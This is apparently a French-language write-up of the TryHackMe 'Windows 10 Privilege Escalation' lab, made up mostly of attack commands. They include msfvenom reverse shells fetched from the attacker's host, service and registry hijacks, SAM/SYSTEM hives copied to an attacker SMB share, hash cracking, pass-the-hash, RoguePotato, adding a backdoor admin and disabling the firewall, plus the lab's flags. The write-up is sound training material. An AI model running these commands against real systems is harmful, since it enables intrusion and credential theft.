#  Windows 10 Privilege Escalation - Write-up

## Informations générales

- **Plateforme** : TryHackMe
- **Room** : [Windows 10 Privilege Escalation](https://tryhackme.com/room/windows10privesc)
- **Difficulté** : Medium
- **OS** : Windows 10
- **Objectif** : Pratiquer différentes techniques d'élévation de privilèges sur Windows
- **Date de réalisation** : 12 mai 2026

## Contexte

Cette room propose une VM Windows 10 intentionnellement vulnérable pour pratiquer diverses techniques d'élévation de privilèges. Accès RDP disponible avec les credentials : `user:password321`

## Préparation

### Connexion initiale

```bash
xfreerdp /u:user /p:password321 /cert:ignore /v:MACHINE_IP
```

### Génération du reverse shell

```bash
# Sur Kali
msfvenom -p windows/x64/shell_reverse_tcp LHOST=VOTRE_IP LPORT=4444 -f exe -o reverse.exe
python3 -m http.server

# Listener
nc -nvlp 4444
```

```powershell
# Sur Windows
curl VOTRE_IP:8000/reverse.exe -o reverse.exe
```

## Techniques d'élévation de privilèges

### 1. Service Exploits - Insecure Service Permissions

**Vulnérabilité** : Permissions modifiables sur la configuration du service `daclsvc`

```cmd
# Vérification des permissions
C:\PrivEsc\accesschk.exe /accepteula -uwcqv user daclsvc

# Interrogation du service
sc qc daclsvc

# Modification du binpath
sc config daclsvc binpath= "\"C:\Users\user\Desktop\reverse.exe\""

# Démarrage du service
net start daclsvc
```

**BINARY_PATH_NAME original** : `"C:\Program Files\DACL Service\daclservice.exe"`

**Flag** : `THM{AT_YOUR_SERVICE}`

---

### 2. Service Exploits - Unquoted Service Path

**Vulnérabilité** : Chemin non quoté avec espaces dans `unquotedsvc`

```cmd
# Vérification
sc qc unquotedsvc

# Le BINARY_PATH_NAME sera visible
# C:\Program Files\Unquoted Path Service\Common Files\unquotedpathservice.exe

# Vérification des permissions d'écriture
C:\PrivEsc\accesschk.exe /accepteula -uwdq "C:\Program Files\Unquoted Path Service\"

# Exploitation
copy C:\Users\user\Desktop\reverse.exe "C:\Program Files\Unquoted Path Service\Common.exe"

# Démarrage
net start unquotedsvc
```

**BINARY_PATH_NAME** : `C:\Program Files\Unquoted Path Service\Common Files\unquotedpathservice.exe`

**Flag** : `THM{QUOTES_EVERYWHERE}`

---

### 3. Service Exploits - Weak Registry Permissions

**Vulnérabilité** : Permissions faibles sur la clé de registre du service `regsvc`

```cmd
# Vérification
sc qc regsvc

# Vérification des permissions registre
C:\PrivEsc\accesschk.exe /accepteula -uvwqk HKLM\System\CurrentControlSet\Services\regsvc

# Modification du registre
reg add HKLM\SYSTEM\CurrentControlSet\services\regsvc /v ImagePath /t REG_EXPAND_SZ /d C:\Users\user\Desktop\reverse.exe /f

# Démarrage
net start regsvc
```

**Flag** : `THM{INSECURE_SVC_CONFIG}`

---

### 4. Service Exploits - Insecure Service Executables

**Vulnérabilité** : Exécutable du service `filepermsvc` modifiable par tous

```cmd
# Vérification
sc qc filepermsvc

# Vérification permissions
C:\PrivEsc\accesschk.exe /accepteula -quvw "C:\Program Files\File Permissions Service\filepermservice.exe"

# Remplacement du binaire
copy C:\Users\user\Desktop\reverse.exe "C:\Program Files\File Permissions Service\filepermservice.exe" /Y

# Démarrage
net start filepermsvc
```

---

### 5. Registry - AutoRuns

**Vulnérabilité** : Programme AutoRun modifiable

```cmd
# Vérification registre AutoRun
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run

# Vérification permissions
C:\PrivEsc\accesschk.exe /accepteula -wvu "C:\Program Files\Autorun Program\program.exe"

# Remplacement
copy C:\Users\user\Desktop\reverse.exe "C:\Program Files\Autorun Program\program.exe" /Y
```

**Action** : Redémarrer la machine pour déclencher le reverse shell

---

### 6. Registry - AlwaysInstallElevated

**Vulnérabilité** : Politique AlwaysInstallElevated activée

```cmd
# Vérification
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

```bash
# Génération MSI malveillant
msfvenom -p windows/x64/shell_reverse_tcp LHOST=VOTRE_IP LPORT=4444 -f msi -o reverse.msi
python3 -m http.server
```

```powershell
# Sur Windows
curl VOTRE_IP:8000/reverse.msi -o reverse.msi
```

```cmd
# Installation
msiexec /quiet /qn /i C:\Users\user\Desktop\reverse.msi
```

---

### 7. Passwords - Registry

**Technique** : Récupération des credentials d'autologon dans le registre

```cmd
# Recherche générale
reg query HKLM /f password /t REG_SZ /s

# Clé spécifique Winlogon
reg query "HKLM\Software\Microsoft\Windows NT\CurrentVersion\winlogon"
```

**Credentials trouvés** : `admin:password123`

**Flag** : `THM{WHAT_IS_MY_PASSWORD}`

---

### 8. Passwords - Saved Credentials

**Technique** : Exploitation des credentials sauvegardés

```cmd
# Liste des credentials sauvegardés
cmdkey /list

# Exécution avec credentials sauvegardés
runas /savecred /user:admin C:\Users\admin\Desktop\reverse.exe
```

---

### 9. Passwords - SAM (Security Account Manager)

**Technique** : Extraction et cracking des hash SAM

```bash
# Sur Kali - Serveur SMB
python3 /usr/share/doc/python3-impacket/examples/smbserver.py share .
```

```cmd
# Sur Windows - Copie des fichiers
copy C:\Windows\Repair\SAM \\VOTRE_IP\share\
copy C:\Windows\Repair\SYSTEM \\VOTRE_IP\share\
```

```bash
# Extraction des hash
git clone https://github.com/Tib3rius/creddump7
pip3 install pycrypto
python3 creddump7/pwdump.py SYSTEM SAM
```

**Hash NTLM admin** : `a9fdfa038c4b75ebc76dc855dd74f0da`

```bash
# Cracking avec hashcat
hashcat -m 1000 --force hash.txt /usr/share/wordlists/rockyou.txt
```

**Passwords crackés** :
- `admin:password123`
- `Administrator:Passw0rd!`

---

### 10. Passwords - Pass-the-Hash

**Technique** : Authentification avec le hash NTLM

```bash
pth-winexe -U 'admin%aad3b435b51404eeaad3b435b51404ee:a9fdfa038c4b75ebc76dc855dd74f0da' //MACHINE_IP cmd.exe
```

---

### 11. Scheduled Tasks

**Vulnérabilité** : Script de tâche planifiée modifiable

```cmd
# Visualisation du script
type C:\DevTools\CleanUp.ps1

# Vérification permissions
C:\PrivEsc\accesschk.exe /accepteula -quvw user C:\DevTools\CleanUp.ps1

# Modification
echo C:\Users\user\Desktop\reverse.exe >> C:\DevTools\CleanUp.ps1
```

**Action** : Attendre l'exécution de la tâche planifiée ou la déclencher manuellement

**Flag** : `THM{TASK_COMPLETED}`

---

### 12. Insecure GUI Apps

**Technique** : Exploitation d'application GUI avec privilèges élevés

```cmd
# Vérification des privilèges de l'application
tasklist /V | findstr mspaint.exe
```

**Procédure** :
1. Ouvrir AdminPaint depuis le bureau
2. File → Open
3. Dans la boîte de dialogue, changer le filtre pour "All Files (*.*)"
4. Naviguer vers `C:\Windows\System32\cmd.exe`
5. Clic droit → Open
6. Shell administrateur obtenu

---

### 13. Startup Apps

**Vulnérabilité** : Dossier StartUp accessible en écriture

```cmd
# Vérification permissions
C:\PrivEsc\accesschk.exe /accepteula -d "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp"

# Création du raccourci
cscript C:\PrivEsc\CreateShortcut.vbs
```

**Action** : Redémarrer pour déclencher le reverse shell

---

### 14. Token Impersonation - Rogue Potato

**Prérequis** : Privilèges SeImpersonate ou SeAssignPrimaryToken

```bash
# Sur Kali - Redirecteur socat
sudo socat tcp-listen:135,reuseaddr,fork tcp:MACHINE_IP:9999
```

```cmd
# Obtenir un shell "local service"
C:\PrivEsc\PSExec64.exe -i -u "nt authority\local service" C:\Users\user\Desktop\reverse.exe

# Vérifier les privilèges
whoami /priv

# Exploitation Rogue Potato
C:\PrivEsc\RoguePotato.exe -r VOTRE_IP -e "C:\Users\user\Desktop\reverse.exe" -l 9999
```

**Privilèges requis** : `SeImpersonatePrivilege` et `SeAssignPrimaryTokenPrivilege`

**Flag** : `THM{SEFLAGPRIVILEGE}`

---

### 15. DLL Hijacking

**Technique** : Exploitation de DLL manquante ou mal configurée

```cmd
# Vérification du programme vulnérable
C:\PrivEsc\dllhijackservice.exe
```

**Flag** : `THM{EZ_DLL_PROXY_4ME}`

---

## Récapitulatif des Flags

| Technique | Flag |
|-----------|------|
| Service Permissions | THM{AT_YOUR_SERVICE} |
| Unquoted Service Path | THM{QUOTES_EVERYWHERE} |
| Weak Registry Permissions | THM{INSECURE_SVC_CONFIG} |
| Scheduled Tasks | THM{TASK_COMPLETED} |
| Saved Credentials | THM{WHAT_IS_MY_PASSWORD} |
| Token Impersonation | THM{SEFLAGPRIVILEGE} |
| DLL Hijacking | THM{EZ_DLL_PROXY_4ME} |

## Outils utilisés

- **accesschk.exe** : Vérification des permissions Windows (Sysinternals)
- **msfvenom** : Génération de payloads
- **impacket** : Outils réseau (SMB, PSExec)
- **creddump7** : Extraction de hash SAM
- **hashcat** : Cracking de mots de passe
- **socat** : Redirection de ports
- **PSExec64** : Exécution en tant que autre utilisateur
- **RoguePotato** : Exploitation de token impersonation
- **xfreerdp** : Client RDP
- **netcat** : Listener pour reverse shell

## Méthodologie générale d'énumération

### 1. Enumération système

```cmd
systeminfo
whoami /priv
whoami /groups
net user
net localgroup administrators
```

### 2. Enumération des services

```cmd
sc query
wmic service list brief
```

### 3. Enumération du registre

```cmd
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

### 4. Enumération des tâches planifiées

```cmd
schtasks /query /fo LIST /v
```

### 5. Scripts d'énumération automatisés

```powershell
# WinPEAS
.\winPEASx64.exe

# PowerUp
Import-Module .\PowerUp.ps1
Invoke-AllChecks
```

## Points clés à retenir

1. **Services Windows** : Toujours vérifier les permissions sur :
   - Les exécutables de services
   - Les clés de registre associées
   - Les configurations de services
   - Les chemins non quotés avec espaces

2. **Registre Windows** : Source d'information pour :
   - Credentials stockés (Winlogon, autres)
   - Configurations vulnérables (AlwaysInstallElevated)
   - Services et applications au démarrage

3. **Tâches planifiées** : Vérifier :
   - Scripts exécutés périodiquement
   - Permissions sur les fichiers exécutés
   - Contexte d'exécution (SYSTEM, Administrator)

4. **Token Impersonation** : 
   - Puissant avec SeImpersonate ou SeAssignPrimaryToken
   - Techniques : Rogue Potato, Juicy Potato, PrintSpoofer

5. **GUI Apps** : 
   - Applications exécutées avec privilèges élevés
   - Peuvent donner accès à un shell avec leurs privilèges
   - Méthode : File → Open → cmd.exe

6. **SAM/SYSTEM** : 
   - Contiennent les hash NTLM de tous les comptes locaux
   - Localisations : C:\Windows\Repair, C:\Windows\System32\config
   - Nécessite extraction + cracking ou Pass-the-Hash

7. **DLL Hijacking** :
   - Exploiter les DLL manquantes ou mal configurées
   - Vérifier l'ordre de recherche des DLL par Windows

## Commandes utiles pour OSCP

```cmd
# Vérification rapide des permissions
icacls "C:\chemin\vers\fichier"
accesschk.exe -uwcqv "utilisateur" "nom_service"

# Modification de service
sc config nom_service binpath= "cmd /c commande"
sc stop nom_service
sc start nom_service

# Ajout d'utilisateur admin
net user hacker Password123! /add
net localgroup administrators hacker /add

# Désactivation du firewall
netsh advfirewall set allprofiles state off

# Enumération réseau
ipconfig /all
route print
arp -a
netstat -ano
```

## Ressources complémentaires

### Cours et formations
- [Windows Privilege Escalation for OSCP & Beyond - Udemy](https://www.udemy.com/course/windows-privilege-escalation/) par Tib3rius
- [Windows Privilege Escalation - TryHackMe](https://tryhackme.com/room/windowsprivesc20)
- [Windows PrivEsc Arena - TryHackMe](https://tryhackme.com/room/windowsprivescarena)

### Cheat Sheets et guides
- [PayloadsAllTheThings - Windows Privilege Escalation](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md)
- [HackTricks - Windows Local Privilege Escalation](https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation)
- [LOLBAS Project](https://lolbas-project.github.io/) - Living Off The Land Binaries

### Outils d'énumération
- [WinPEAS](https://github.com/carlospolop/PEASS-ng/tree/master/winPEAS)
- [PowerUp](https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1)
- [Windows Exploit Suggester](https://github.com/AonCyberLabs/Windows-Exploit-Suggester)
- [Seatbelt](https://github.com/GhostPack/Seatbelt)

### Exploits Token Impersonation
- [RoguePotato](https://github.com/antonioCoco/RoguePotato)
- [JuicyPotato](https://github.com/ohpe/juicy-potato)
- [PrintSpoofer](https://github.com/itm4n/PrintSpoofer)

---

## Notes personnelles

- Room excellente pour la préparation OSCP/PJPT
- Couvre la majorité des techniques classiques de PrivEsc Windows
- Pratique sur environnement contrôlé avant tests réels
- À refaire régulièrement pour maintenir les compétences

---

**Tags** : #TryHackMe #Windows #PrivilegeEscalation #OSCP #PJPT #Pentesting #CTF #RNCP

**Statut** : ✅ Complété

**Prochaines étapes** :
- [ ] Pratiquer sur Windows PrivEsc Arena
- [ ] Approfondir Token Impersonation
- [ ] Créer un lab personnel avec ces vulnérabilités
